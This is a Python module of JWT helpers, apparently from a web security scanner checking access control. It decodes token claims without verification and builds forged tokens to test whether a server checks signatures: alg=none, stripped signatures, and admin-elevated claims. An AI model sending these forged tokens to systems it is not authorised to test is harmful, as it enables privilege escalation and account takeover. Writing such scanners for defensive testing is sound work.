"""JWT helpers: claim decoding (no verification) + A01 tamper probes.

A01:2025 explicitly covers "manipulation of ... JWT access control tokens".
We decode claims to auto-label a role's principal/tenant and to seed the
ValueGraph, and we build tamper variants to test whether the server actually
verifies the signature. We never crack keys — `kid` oddities are reported only.
"""
from __future__ import annotations

import base64
import json
from typing import Any, Optional


def _b64url_decode(seg: str) -> bytes:
    pad = "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg + pad)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def looks_like_jwt(token: str) -> bool:
    parts = token.split(".")
    if len(parts) != 3:
        return False
    try:
        hdr = json.loads(_b64url_decode(parts[0]))
        return "alg" in hdr
    except Exception:
        return False


def decode_claims(token: str) -> Optional[dict[str, Any]]:
    """Decode the payload without verifying. Returns None if not a JWT."""
    if not looks_like_jwt(token):
        return None
    try:
        return json.loads(_b64url_decode(token.split(".")[1]))
    except Exception:
        return None


def decode_header(token: str) -> Optional[dict[str, Any]]:
    if not looks_like_jwt(token):
        return None
    try:
        return json.loads(_b64url_decode(token.split(".")[0]))
    except Exception:
        return None


# Claim keys that commonly carry identity / privilege / tenant.
PRINCIPAL_KEYS = ("sub", "user_id", "userId", "uid", "id", "email", "preferred_username")
ROLE_KEYS = ("role", "roles", "scope", "scopes", "authorities", "groups", "isAdmin", "admin")
TENANT_KEYS = ("tenant", "tenant_id", "tenantId", "org", "org_id", "account", "aud")


def principal_from_claims(claims: dict[str, Any]) -> Optional[str]:
    for k in PRINCIPAL_KEYS:
        if k in claims and claims[k] not in (None, ""):
            return f"{k}:{claims[k]}"
    return None


def identity_values(claims: dict[str, Any]) -> list[tuple[str, str]]:
    """(value, key) pairs worth harvesting into the ValueGraph."""
    out = []
    for k in PRINCIPAL_KEYS + TENANT_KEYS:
        if k in claims and isinstance(claims[k], (str, int)):
            out.append((str(claims[k]), k))
    return out


# --------------------------------------------------------------------------- #
# Tamper probes — each returns a (label, token) for the server to reject (good)
# or accept (vulnerable). The scanner sends these and watches for acceptance.
# --------------------------------------------------------------------------- #
def tamper_alg_none(token: str) -> Optional[tuple[str, str]]:
    """Re-sign with alg=none and empty signature."""
    hdr = decode_header(token)
    payload = token.split(".")[1] if looks_like_jwt(token) else None
    if not hdr or payload is None:
        return None
    hdr2 = dict(hdr)
    hdr2["alg"] = "none"
    new_hdr = _b64url_encode(json.dumps(hdr2, separators=(",", ":")).encode())
    return "alg_none", f"{new_hdr}.{payload}."


def tamper_strip_signature(token: str) -> Optional[tuple[str, str]]:
    """Keep header+payload, drop signature bytes (empty sig)."""
    if not looks_like_jwt(token):
        return None
    h, p, _ = token.split(".")
    return "strip_sig", f"{h}.{p}."


def tamper_elevate_claim(token: str, elevations: dict[str, Any]) -> Optional[tuple[str, str]]:
    """Edit privilege claims but KEEP the original signature.

    Server must reject (signature no longer matches). Acceptance = not verifying.
    """
    claims = decode_claims(token)
    if claims is None:
        return None
    hdr = token.split(".")[0]
    sig = token.split(".")[2]
    new = dict(claims)
    new.update(elevations)
    new_payload = _b64url_encode(json.dumps(new, separators=(",", ":")).encode())
    return "elevated_claim", f"{hdr}.{new_payload}.{sig}"


DEFAULT_ELEVATIONS = {"role": "admin", "isAdmin": True, "admin": True, "scope": "admin"}


def all_tamper_variants(token: str) -> list[tuple[str, str]]:
    variants = []
    for fn in (tamper_alg_none, tamper_strip_signature):
        v = fn(token)
        if v:
            variants.append(v)
    v = tamper_elevate_claim(token, DEFAULT_ELEVATIONS)
    if v:
        variants.append(v)
    # also: elevated claims re-signed with empty/none (combines both)
    claims = decode_claims(token)
    if claims is not None:
        elevated = dict(claims)
        elevated.update(DEFAULT_ELEVATIONS)
        payload = _b64url_encode(json.dumps(elevated, separators=(",", ":")).encode())
        hdr = {"alg": "none", "typ": "JWT"}
        new_hdr = _b64url_encode(json.dumps(hdr, separators=(",", ":")).encode())
        variants.append(("alg_none_elevated", f"{new_hdr}.{payload}."))
    return variants


def kid_note(token: str) -> Optional[str]:
    """Report (not exploit) suspicious kid header values."""
    hdr = decode_header(token)
    if not hdr or "kid" not in hdr:
        return None
    kid = str(hdr["kid"])
    if any(c in kid for c in ("/", "..", "'", '"', ";", " ")):
        return f"kid header contains injection-prone chars: {kid!r}"
    return None
